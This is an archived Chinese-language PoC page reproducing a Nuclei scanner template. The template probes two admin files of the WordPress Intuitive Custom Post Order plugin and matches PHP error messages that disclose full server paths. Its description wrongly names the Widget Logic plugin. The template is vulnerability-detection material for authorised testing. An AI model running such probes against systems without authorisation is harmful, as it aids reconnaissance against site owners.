---
title: 'wp-intuitive-custom-post-order-fpd: WordPress Plugin Intuitive Custom Post Order - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Plugin Intuitive Custom Post Order
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-intuitive-custom-post-order-fpd.yaml
biupoc_url: https://poc.biu.life/ti/qSufIeFaK0EAkOQWmInq7g6xLZq3DG6Y-vc9oOfpYW_LFjXVf3_MjHEO69MG_Nbe_N5f78jYEnkTEiIOzQc7e60eMLFxJSmWY9ORIrxR7YTXMxRa_Not6U_WEeV-pFpjXKeEG8JUE4_Ff6zDTQ
references:
- https://s4e.io/tools/wordpress-plugin-intuitive-custom-post-order-full-path-disclosure-3425
---

# wp-intuitive-custom-post-order-fpd: WordPress Plugin Intuitive Custom Post Order - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qSufIeFaK0EAkOQWmInq7g6xLZq3DG6Y-vc9oOfpYW_LFjXVf3_MjHEO69MG_Nbe_N5f78jYEnkTEiIOzQc7e60eMLFxJSmWY9ORIrxR7YTXMxRa_Not6U_WEeV-pFpjXKeEG8JUE4_Ff6zDTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin Intuitive Custom Post Order
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Widget Logic plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-intuitive-custom-post-order-fpd

info:
  name: WordPress Plugin Intuitive Custom Post Order - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Widget Logic plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/intuitive-custom-post-order/
  metadata:
    max-request: 1
    verified: false
    publicwww-query: "/plugins/intuitive-custom-post-order/"
  tags: debug,wordpress,fpd,vuln,intuitive-custom-post-order,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/intuitive-custom-post-order/admin/settings.php"
      - "{{BaseURL}}/wp-content/plugins/intuitive-custom-post-order/admin/settings-network.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "plugins/intuitive-custom-post-order/")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4a0a00473045022100fcc794029a9bea3072f6d5b8360ef7973bcd3f68df56e66b436368d91875843f02204d0fe49d08fd704219e9b06de557a3b4d2ebe0ba94fbeea447ae8840738263ee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-intuitive-custom-post-order-fpd-wordpress-plugin-intuitive-custom-post-order-full-path.yaml`](../../pocs/2026/2026_wp-intuitive-custom-post-order-fpd-wordpress-plugin-intuitive-custom-post-order-full-path.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-intuitive-custom-post-order-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-intuitive-custom-post-order-full-path-disclosure-3425
